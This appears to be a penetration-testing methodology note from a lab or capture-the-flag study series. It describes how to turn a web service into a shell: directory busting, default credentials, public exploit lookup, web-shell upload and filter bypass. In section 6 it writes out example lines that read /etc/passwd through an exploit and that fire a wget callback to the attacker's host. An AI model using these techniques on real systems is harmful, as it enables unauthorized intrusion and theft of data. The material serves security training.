# 02 · Web & Foothold

Web was my most common way in. This is the order that reliably turned a web service into a
shell.

> Placeholders: `$TARGET` = box IP/host, `$KALI` = my IP, `$PORT` = listener port.

## 1. Fingerprint, then directory-bust

```bash
whatweb http://$TARGET
gobuster dir -u http://$TARGET \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x php,txt,zip,bak -t 50
```

Pin the **product and exact version**. Then one of two paths:

- known product + version → hunt a public exploit,
- custom app → test it by hand for the OWASP classes.

## 2. Authentication, in order

1. **Defaults** — `admin:admin`, vendor defaults, demo/sample accounts. This alone opened a
   large share of boxes.
2. **Looted creds** — anything from configs, DBs, logs, FTP (see the loot sweep).
3. **Bypass** — SQLi in the login, logic flaws, mass-assignment of a role/confirm field, or
   a public auth-bypass CVE.

## 3. Find the kill

```bash
searchsploit <product> <version>
```

Then cross-check: [Exploit-DB](https://www.exploit-db.com/) ·
[NVD](https://nvd.nist.gov/) · the vendor advisory · a GitHub PoC.

**Watch the version boundary.** An exploit for an older CVE fails against a build patched in
`X.Y.Z` even if the release year looks right — pivot to the CVE whose range actually covers
the target.

**Public PoCs assume the wrong environment.** They hardcode Windows paths, default keys, or
strict response-string checks. Read the target config (`/phpinfo.php`, custom keys, exact
web root) and adjust the script's request/validation logic to match.

## 4. Authenticated admin → RCE

Once inside a panel, the routes to code execution that kept working:

- **File upload** → web shell. If filtered, see
  [file-upload bypass](../techniques/initial-access/file-upload-bypass.md) (magic bytes,
  `.phtml`/`.php5`, archive extraction, `zip://`).
- **Template / theme editors** — editing a server-side template *is* code execution.
- **Built-in terminals / "run command"** features.
- **Authenticated-RCE CVE** for the product.

## 5. Unauthenticated RCE

[SQLi](../techniques/initial-access/sql-injection.md) ·
[command injection](../techniques/initial-access/command-injection.md) ·
[LFI/RFI](../techniques/initial-access/file-inclusion-lfi-rfi.md) ·
template/expression injection (OGNL) ·
[deserialization](../techniques/initial-access/deserialization.md) ·
a direct [CVE RCE](../techniques/initial-access/known-cve-rce.md).

## 6. Verify before you fire

My biggest time-saver. Prove the bug *non-destructively* first, then go loud:

- read a benign file — `--read-file /etc/passwd` — or trigger an out-of-band callback
  (`wget http://$KALI/x`) **before** launching a reverse shell. That separates "exploit
  failed" from "shell/routing failed."
- **Aim at the exact vulnerable endpoint**, not the site root. The homepage often only
  serves static frontend; the bug lives on a specific path (e.g. `/pdf`, `/api/...`).

→ next: [Getting a Shell](03-getting-a-shell.md)

*— boaz*
